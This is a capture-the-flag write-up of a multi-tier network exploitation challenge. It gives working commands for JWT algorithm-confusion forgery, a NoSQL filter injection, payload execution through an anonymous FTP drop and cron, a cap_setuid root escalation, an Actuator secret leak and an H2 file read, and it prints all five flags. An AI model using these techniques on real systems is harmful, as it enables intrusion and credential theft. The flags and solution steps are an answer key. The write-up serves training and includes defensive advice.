# Shadow Network — an "operations disabled" decoy, HS256 signed with an RSA PEM, and a private key parked in LDAP

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | Shadow Network |
| **Category** | Network Exploitation (NX) — multi-tier pivot chain |
| **Difficulty** | Multi-tier mission · 5 of 5 flags (890 pts) |
| **Target** | SSH `<access-ip>:22022` → operator workstation `10.10.0.5`; estate `10.10.1.0/24 → 10.10.2.0/24 → 10.10.3.0/24` |
| **Flags** | 5 flags — `FLAG{VELORIS-PORTAL-7A1C9E4B22D08F63}`, `FLAG{Lyra-Root-07032c195469}`, `FLAG{VELORIS-PIPELINE-B4E2F09A7C1D3856}`, `FLAG{VELORIS-MONITOR-3F8A6D2E9B0C4715}`, `FLAG{VELORIS-CAMPAIGN-36EF6B06A828DE7F}` |

**Print edition:** [`pdf/shadow-network.pdf`](../pdf/shadow-network.pdf)

## TL;DR

One SSH foothold on an operator workstation, three routed zones that each reach only the next, five
flags. The chain runs: the "employee intranet portal" advertises a GraphQL API that answers every
operation with `403 operations disabled` — a decoy, because the real surface is plain REST under
`/api/`, where `/api/auth/keys` publishes the portal's RSA public key unauthenticated. The JWT verifier
accepts `HS256` and uses that PEM as the **HMAC secret** (algorithm confusion), so an admin token is a
30-line forgery; `/api/admin/users` then hands over the portal flag and a `svc_identity` bcrypt hash. The
identity host's anonymous FTP drop is executed by `run-parts` as `ldap_admin` (dot-free filename), giving
the directory flag and the LDAP root password; `cn=ci_deploy`'s `sshPublicKey` attribute contains an RSA
**private key**, which opens the CI host where `python3.11 cap_setuid+ep` is root. A subnet sweep finds
the monitoring service on `10.10.2.20:8080` (not the obvious host), its Actuator `/env` leaks the vault
SSH key, and H2's `FILE_READ()` on the vault returns the campaign identifier — which the estate's own
`verify_flag` confirms. Five flags, 890 points, no unreachable slot.

## The brief

> The corpus pulled out of Aldwych points inward — to the pipeline that actually deploys every attack,
> running inside Veloris Dynamics, an industrial-automation firm in northern Denmark and a vendor front
> in the Relay, The Broadcaster's web of captured suppliers and servers. Buried in Veloris is the first
> hard proof the taskforce has chased since the broadcasts began: the deployment campaign identifier, the
> single tag that ties every separate attack into one operation.
>
> The warrant covers Relay infrastructure, and the taskforce has already seized a single foothold inside
> Veloris: an operator workstation. The network is split into four tiers, and the routing lets each tier
> reach only the next — so the campaign identifier, locked in a restricted database vault three tiers
> deep, is never directly in reach. Between you and it stand an employee intranet portal, a corporate
> identity directory, a CI/CD pipeline runner, and an internal monitoring service; each misconfiguration
> you work through hands you the credential or access for the next hop.

**Flag format:** `FLAG{...}` · **Skills:** Database Exploitation, Network Exploitation

## What we were looking at

| Item | Detail |
|---|---|
| Target | operator workstation `<access-ip>:22022` → internal `10.10.0.0/16` |
| Services | portal `10.10.1.10:80` (nginx → Express), identity `10.10.1.20` (`:22 :389 :2121`), ci-runner `10.10.2.10` (`:22 :80`), monitoring `10.10.2.20` (`:8080`, plus a `:9001` decoy), vault `10.10.3.10` (`:22`) |
| Supplied artefacts | `john`, `/opt/wordlists/` (252 lines), `nmap`, `curl` |
| Credentials | `svc_identity` "old_password" `Veloris2019!winterfell` (dead by design); `svc_identity` brute-forced to `sunshine` |

Veloris Dynamics is the Relay vendor whose deployment pipeline carries every attack. We held a single
operator account and had to walk four tiers; each zone is routed through per-subnet ACL routers
`10.10.X.2`, so every sweep happens from the inside of the previous zone.

## Mission map

| Tier | Host | Trust boundary | What it gave us |
|---|---|---|---|
| 0 | workstation `10.10.0.5` | foothold (SSH key in the handout) | tier 1 only; `nmap -sT -p 1` as a live-host oracle |
| 1 | portal `10.10.1.10:80` | first hop | REST API behind a GraphQL decoy → `HS256` signed with the published RSA PEM → admin users list; **Cobalt Conduit_1** + `svc_identity` hash |
| 2 | identity `10.10.1.20` | portal → identity | anonymous FTP write + `run-parts` cron as `ldap_admin` → directory flag + LDAP rootpw; **Cobalt Conduit_2** |
| 3 | ci-runner `10.10.2.10` | identity → CI | `cn=ci_deploy sshPublicKey` = private key; `python3.11 cap_setuid+ep` → root; **Cobalt Conduit_3** |
| 4 | monitoring `10.10.2.20:8080` | CI → monitoring | Actuator `/env` (`show-values=ALWAYS`, no-op sanitizer) → vault SSH key + monitor flag; **Cobalt Conduit_4** |
| 5 | vault `10.10.3.10` | monitoring → vault | H2 `FILE_READ()` as the DB service account → campaign identifier; **Cobalt Conduit_5** |

### Chain at a glance

```text
 [0] operator workstation <access-ip>:22022   →  tier 1 only; 10.10.X.2 are the ACL routers
      ▼
 [1] portal 10.10.1.10:80    nginx → Express; /graphql is a 403 decoy
      │  GET /api/auth/keys (no auth) → RSA public key + kid "portal-rs256"
      │  alg confusion: HS256 HMAC key = that PEM text → role=admin
      │  GET /api/admin/users?filter[username][$ne]=x → audit_sink note
      ├─▶ Cobalt Conduit_1  FLAG{VELORIS-PORTAL-7A1C9E4B22D08F63}
      │  same response: svc_identity bcrypt hash → "sunshine"
      ▼
 [2] identity 10.10.1.20     anonymous FTP write → /var/ftp/incoming (0777, 0755 on upload)
      │  cron: run-parts as ldap_admin (dot-free filename only) ; */4 find -delete
      │  /etc/ldap/flag.txt + slapd.conf rootpw ; LDAP cn=ci_deploy sshPublicKey = PRIVATE key
      ├─▶ Cobalt Conduit_2  FLAG{Lyra-Root-07032c195469}
      ▼
 [3] ci-runner 10.10.2.10    ssh -i ci_key ci_deploy ; python3.11 cap_setuid+ep → setuid(0)
      ├─▶ Cobalt Conduit_3  FLAG{VELORIS-PIPELINE-B4E2F09A7C1D3856}
      ▼
 [4] monitoring 10.10.2.20:8080   Spring Boot /actuator/env (show-values=ALWAYS)
      │  vault.ssh.deploy_user + vault private key ; :9001 is a tarpit
      ├─▶ Cobalt Conduit_4  FLAG{VELORIS-MONITOR-3F8A6D2E9B0C4715}
      ▼
 [5] vault 10.10.3.10        H2 on loopback 9092/8082 (fw-h2.sh) ; ~/.h2.server.properties
      └─▶ Cobalt Conduit_5  FLAG{VELORIS-CAMPAIGN-36EF6B06A828DE7F}   (verify_flag: CORRECT)
```

## Flag ledger

| Flag | Slot | Host / path |
|---|---|---|
| `FLAG{VELORIS-PORTAL-7A1C9E4B22D08F63}` | Cobalt Conduit_1 (210) | portal — `audit_sink` account `note` via `/api/admin/users` |
| `FLAG{Lyra-Root-07032c195469}` | Cobalt Conduit_2 (130) | identity — `/etc/ldap/flag.txt` (also the LDAP root password) |
| `FLAG{VELORIS-PIPELINE-B4E2F09A7C1D3856}` | Cobalt Conduit_3 (210) | ci-runner — `/root/flag.txt` |
| `FLAG{VELORIS-MONITOR-3F8A6D2E9B0C4715}` | Cobalt Conduit_4 (130) | monitoring — `veloris.monitor.flag` in Actuator `/env` |
| `FLAG{VELORIS-CAMPAIGN-36EF6B06A828DE7F}` | Cobalt Conduit_5 (210) | vault — `/opt/vault/campaign_identifier.txt` via H2 `FILE_READ()` |

## Reconnaissance

1. Sweep each subnet from inside the previous one — cross-tier traffic routes through the ACL routers:

```text
10.10.1.1 .2 .10 .20     -> portal :80, identity :22 :389 :2121
10.10.2.10 .20           -> ci-runner :22 :80, monitoring :8080 :9001(decoy)
10.10.3.10               -> vault :22 (everything else refused)
```

2. Host discovery cannot rely on ICMP: `nmap -sT -p 1 --open` (a closed port returning RST) is the
reliable live-host oracle.

**Read:** the zones are reachable only in order, and each host's open ports told us which service was the
intended hop — with one trap: the "monitoring service" named in the brief is *not* on the CI host.

## The investigation

**Phase 1 — the portal's documented-looking surface is a decoy.** `10.10.1.10` is nginx → Express.
`GET /` returns 33 bytes of text; `GET /graphql` returns
`{"schema":"introspection-only","types":["User","Token"]}`, and every other method on `/graphql` returns
`403 {"error":"operations disabled"}`. That stub survived ~40k path probes, every Host header,
JWT/header/param matrices, prototype-pollution bodies, multipart GraphQL, WebDAV and a full 65535-port
scan from *inside the same subnet* — because **GraphQL was never the API**.

The real surface is plain REST, and it sits one segment deeper than a wordlist looks: **multi-segment
paths**. `/api/auth/keys` answers without authentication and publishes the portal's RSA public key and
its `kid` (`portal-rs256`); `/api/admin/users` answers `401 invalid token`.

**Phase 2 — HS256 signed with the leaked public key.** The verifier accepts `alg: HS256` and uses that
same PEM text as the **HMAC secret** — classic algorithm confusion. Forge the token with the published
`kid`, send
`GET /api/admin/users?filter[username][$ne]=nonexistent`, and every account comes back. `audit_sink`
carries the portal flag in its `note`, and `svc_identity`'s bcrypt hash (`$2y$10$cOHkdbnA9z4MOOjSpFe/TOHZ…`)
cracks to `sunshine` — the credential the portal was supposed to hand to the next hop.

**Phase 3 — the identity host's FTP drop was live.** `10.10.1.20` exposed LDAP, SSH and vsFTPd. Anonymous
LDAP leaked `cn=svc_identity … description: old_password: Veloris2019!winterfell` — explicitly the *old*
password, a dead credential by design. The FTP allowed anonymous upload into `/var/ftp/incoming` (0777),
and uploaded files vanished after a few minutes. Three tells cracked it: uploaded files keep mode **0755**
(meant to be *executed*, not read); files vanish on a timer (something consumes the directory); and one
payload that wrote its output *outside* the drop revealed the consumer. `/etc/cron.d` named it:

```text
*/4 * * * * root      find /var/ftp/incoming/ -type f -delete
*/1 * * * * ldap_admin run-parts /var/ftp/incoming/
```

`run-parts` is the puzzle: it executes only names matching `[A-Za-z0-9_-]+` and requires the executable
bit. Every earlier payload was named `*.sh` — silently skipped, and deleted by the cleanup cron, so the
box looked dead while it was running a filename filter we had not matched. A dot-free `payload` executed
within 60 s as `ldap_admin`, the group that can read `/etc/ldap/flag.txt` **and** `/etc/ldap/slapd.conf`,
where the flag and the directory root password are the same string.

**Phase 4 — the directory handed out a private key.** As `cn=admin,dc=veloris,dc=local` with that rootpw,
`cn=ci_deploy` carried `objectClass: ldapPublicKey` with a 1675-byte `sshPublicKey` — an RSA **private
key parked in the public-key attribute**. It logged in as `ci_deploy@10.10.2.10`.

**Phase 5 — CI/CD root via a file capability.** The CI host is a Drone stand-in
(`{"version":"2.16.0","source":"drone-ci"}`) whose entrypoint advertises the flaw:
`python3.11 cap_setuid+ep`. `os.setuid(0)` is root without a password, and `/root/flag.txt` holds the
pipeline flag.

**Phase 6 — the monitoring service was not on the obvious host.** A sweep of the second tier found
`10.10.2.20:8080` returning `Veloris Dynamics internal monitoring service`. Its Actuator exposes only
`health` and `env`, and `env` runs `management.endpoint.env.show-values=ALWAYS` with a no-op sanitizer
(`keys-to-sanitize = zzz_no_sanitize`). It leaks `vault.ssh.deploy_user`, the vault's RSA private key and
`veloris.monitor.flag`. A second listener on `:9001` announces `CHALLENGE <random hex>` and answers
`DECOY cpu=… mem=… disk=…` — a pure tarpit.

**Phase 7 — the vault.** `10.10.3.10` is SSH-only; the H2 TCP server (9092) and web console (8082) are
firewalled to loopback by `fw-h2.sh`, so the key from the monitoring config is the only way in. As
`deploy_user`, `~/.h2.server.properties` hands over `jdbc:h2:tcp://localhost:9092/vaultdb` /
`h2admin` / `h2-65d922fdf339d7de`. The `DEPLOYMENTS` table holds only `baseline`; the real secret is the
40-byte `/opt/vault/campaign_identifier.txt`, owned by the DB service account — and H2's admin
`FILE_READ()` executes *as the server user*, so it reads a file no local user can.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| Attack `/graphql` directly (~40k path probes, JWT/header matrices, proto-pollution, multipart, WebDAV) | constant `403 operations disabled` | that GraphQL was the API — it is the decoy |
| Single-word path enumeration only (`/api`, `/admin`, `/v1`) | 404s | that the API had one-segment routes; the live ones are `/api/auth/keys`, `/api/admin/users` |
| Bind as `svc_identity` with `Veloris2019!winterfell` | dead credential by design | the "old_password" is a red herring |
| Name the cron payload `payload.sh` | silently skipped by `run-parts` | dotted filenames are ignored; only `[A-Za-z0-9_-]+` executes |
| Reach the H2 server directly from the monitoring host | loopback-only firewall | the vault SSH key is the only door |
| Probe `10.10.2.20:9001` as a service | `CHALLENGE …` / `DECOY cpu=…` | it is a tarpit, not a hop |

The pattern: two decoys — the GraphQL schema and the `:9001` listener — were designed to absorb effort,
and both looked *more* legitimate than the real path. The tell in each case was a response that answered
in the negative (`operations disabled`) or in a mechanical non-answer (`DECOY`), which is not how a
working service behaves.

## The breakthrough

Two observations, one per half of the estate.

**A `403 "operations disabled"` is a decoy, not a dead end.** It says the *documented* API is off, not
that the host is finished. Enumerating the API root for multi-segment paths found
`/api/auth/keys` — unauthenticated, publishing the signing key — and the verifier's acceptance of `HS256`
turned that public key into a signing key for us.

**`run-parts` is the entire identity puzzle.** It only executes dot-free, executable filenames. Every
payload was named `*.sh` and was therefore skipped *and* deleted, which made a live code-execution
primitive look like a dead box.

## Exploitation

### Tier 1 — portal: algorithm confusion with the published RSA key (Cobalt Conduit_1)

```bash
# the signing key is published without authentication, with its kid
curl -s http://10.10.1.10/api/auth/keys
# {"keys":[{"kid":"portal-rs256","kty":"RSA","alg":"RS256","pem":"-----BEGIN RSA PUBLIC KEY-----…"}]}
```

```python
# the verifier accepts HS256 and uses that PEM text as the HMAC secret
import hmac, hashlib, base64, json, time
b64 = lambda b: base64.urlsafe_b64encode(b).decode().rstrip('=')
hdr = {"alg": "HS256", "typ": "JWT", "kid": "portal-rs256"}
now = int(time.time())
pl  = {"sub": "admin", "username": "admin", "role": "admin", "iat": now, "exp": now + 3600}
signing = f'{b64(json.dumps(hdr, separators=(",", ":")).encode())}.{b64(json.dumps(pl, separators=(",", ":")).encode())}'
sig = b64(hmac.new(open("portal_key.pem", "rb").read(), signing.encode(), hashlib.sha256).digest())
print(f"{signing}.{sig}")
```

```bash
curl -s -H "Authorization: Bearer <token>" \
  'http://10.10.1.10/api/admin/users?filter[username][$ne]=nonexistent'
# every account; audit_sink carries the flag in "note":
FLAG{VELORIS-PORTAL-7A1C9E4B22D08F63}
# the same response leaks svc_identity's bcrypt hash -> "sunshine"
```

### Tier 2 — the FTP drop executed by run-parts (Cobalt Conduit_2)

```bash
python3 -c "import ftplib,io;f=ftplib.FTP();f.connect('10.10.1.20',2121);f.login('anonymous','a@b');f.storbinary('STOR /incoming/payload',io.BytesIO(open('payload','rb').read()))"
# payload (no extension) runs as ldap_admin within 60s:
#   { id; cat /etc/ldap/flag.txt; cat /etc/ldap/slapd.conf; } > /tmp/hunt.txt; chmod 644 /tmp/hunt.txt
```

```text
FLAG{Lyra-Root-07032c195469}          # /etc/ldap/flag.txt
rootpw Lyra-Root-07032c195469          # /etc/ldap/slapd.conf  (flag == credential)
```

### Tier 3 — LDAP hands over a private key, then a file capability is root (Cobalt Conduit_3)

```bash
ldapsearch -x -LLL -o ldif-wrap=no -H ldap://10.10.1.20:389 -D "cn=admin,dc=veloris,dc=local" \
  -w 'Lyra-Root-07032c195469' -b "dc=veloris,dc=local" "(cn=ci_deploy)" sshPublicKey
ssh -i ci_key ci_deploy@10.10.2.10

/usr/local/bin/python3.11 -c 'import os; os.setuid(0); os.system("id; cat /root/flag.txt")'
# uid=0(root) … FLAG{VELORIS-PIPELINE-B4E2F09A7C1D3856}
```

### Tier 4 — Actuator `/env` leaks the vault key (Cobalt Conduit_4)

```bash
curl -s http://10.10.2.20:8080/actuator/env
# vault.ssh.deploy_user, the vault RSA private key,
# veloris.monitor.flag = FLAG{VELORIS-MONITOR-3F8A6D2E9B0C4715}
```

### Tier 5 — H2 `FILE_READ()` on the vault (Cobalt Conduit_5)

```bash
ssh -i vault_key deploy_user@10.10.3.10
java -cp /opt/h2/h2.jar org.h2.tools.Shell -url "jdbc:h2:tcp://localhost:9092/vaultdb" \
  -user h2admin -password 'h2-65d922fdf339d7de' \
  -sql "SELECT FILE_READ('/opt/vault/campaign_identifier.txt')"
```

```sql
SELECT FILE_READ('/opt/vault/campaign_identifier.txt');
-- FLAG{VELORIS-CAMPAIGN-36EF6B06A828DE7F}
```

## Capturing the flag

```text
$ /usr/local/bin/verify_flag "FLAG{VELORIS-CAMPAIGN-36EF6B06A828DE7F}"
[+] CORRECT — campaign identifier verified. Chain complete.
```

Validation: the estate's own `verify_flag` binary confirms the crown value against the brief's
campaign-identifier objective, and an H2 `CREATE ALIAS … Runtime.exec` shell as `h2svc` confirmed the
vault holds nothing else. The other four were read from the host or response that owns them, in the
format the brief states, and all five slots show accepted on the mission board.

## How we solved it — reasoning

- **A negative answer is evidence, not a wall.** `403 operations disabled` and `DECOY cpu=…` both name
  the *absence* of a service; a working hop answers in the affirmative. Both decoys cost us time only
  while we treated them as puzzles.
- **Enumerate the API root, not just words.** The live routes were two segments deep
  (`/api/auth/keys`, `/api/admin/users`); single-word wordlists cannot see them.
- **A published verification key must never be a signing key.** The moment a host hands you a PEM and
  still accepts `HS256`, the estate has told you how to be an admin.
- **A writable drop box plus a scheduled executor is code execution** — and the executor's *filename
  rules*, not the payload, decide whether it runs. `run-parts` ignores dots; `*.sh` was skipped and
  deleted, so the primitive looked dead.
- **Read the attribute, not its name.** `ldapPublicKey` held a private key; the `old_password` was a
  designed dead end.
- **Sweep the subnet before believing a service is missing.** The monitoring host was the sibling
  address, not the CI host the brief implies.
- **The generalisable lesson:** on a long chain, most of the work is deciding what to *abandon*. Each
  tier here was unlocked by dropping an assumption — that GraphQL was the API, that a dotted filename
  would run, that the monitoring service lived on the CI host.

## Traps and gotchas

- **`run-parts` ignores dotted names.** `payload.sh` is skipped *and* deleted; only a dot-free,
  executable name runs.
- **`403 operations disabled` on a documented route does not disable the app.** Look for a second
  surface (REST under `/api/`) and enumerate multi-segment paths.
- **Algorithm confusion is a one-line forgery.** `kid` + `HS256` + the published PEM is enough; you do
  not need the private key.
- **`old_password` in an LDAP description is a dead credential by design.** It binds nothing and SSHes
  nowhere.
- **The `sshPublicKey` attribute held a 1675-byte RSA private key** — never assume an `objectClass`
  matches its contents.
- **Anonymous FTP preserved the uploaded file's 0755 mode** (`file_open_mode=0755`, `anon_umask=022`) —
  the drop is for *execution*, not storage.
- **The monitoring service was not on the CI host**; it was `10.10.2.20:8080`, and `:9001` beside it is a
  decoy.
- **H2's admin `FILE_READ()` executes as the server user**, so a file owned by the DB account is readable
  without any local privesc.

## Defending against this

- **Never publish a verification key and accept `HS256`.** Pin the algorithm per `kid`, refuse key
  material as an HMAC secret, and rotate `kid`s on any exposure.
- **Put the real API behind authentication and stop relying on obscurity.** "Operations disabled" is a
  decoy only while the alternative surface is unauthenticated.
- **Disable anonymous FTP upload, or move it off any directory a cron job executes from.** Never point
  `run-parts` (or any scheduled executor) at a user-writable path.
- **Never store a private key in an LDAP attribute meant for a public key** — enforce a public-key format
  on write; the 1675-byte private key in `ldapPublicKey` was the entire hop.
- **Remove `cap_setuid` from interpreters.** No Python/ruby/perl binary should retain a file capability.
- **Set `management.endpoint.env.show-values=NEVER` and keep real sanitizers enabled.** A no-op
  `keys-to-sanitize` plus `/env` makes the actuator a secret store.
- **Restrict H2's `FILE_READ`/`FILE_WRITE` and keep console ports off routable interfaces** — the admin
  `FILE_READ()` runs as the server user.

## Appendix — credential relay chain

```text
GET /api/auth/keys -> RSA PEM + kid -> HS256 alg confusion -> admin users -> portal flag + svc hash
anonymous FTP write -> run-parts cron (ldap_admin) -> /etc/ldap/flag.txt + rootpw
rootpw -> LDAP cn=ci_deploy sshPublicKey (RSA private key) -> ci_deploy@10.10.2.10
python3.11 cap_setuid+ep -> root -> /root/flag.txt
Actuator /env -> vault SSH key + veloris.monitor.flag
H2 FILE_READ('/opt/vault/campaign_identifier.txt') -> campaign identifier -> verify_flag: CORRECT
```

## Tags

`pivoting`, `multi-tier`, `jwt`, `algorithm-confusion`, `hs256`, `api-enumeration`, `ftp`, `run-parts`,
`cron`, `ldap`, `ssh-key-disclosure`, `cap_setuid`, `spring-boot`, `actuator`, `env-disclosure`, `h2`,
`file-read`, `campaign-identifier`, `fifthdomain`, `adfcsa`, `csc-2026`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance
(access IP `<access-ip>:22022` → operator workstation `10.10.0.5`); instance IPs rotate per deployment and
the estate hostnames above come from the zone sweeps. All five flags were accepted by the platform, and
the crown value was confirmed by the estate's own `verify_flag`. The challenge has since been re-published
on the ADFCSA 2026 Write-Ups board.*
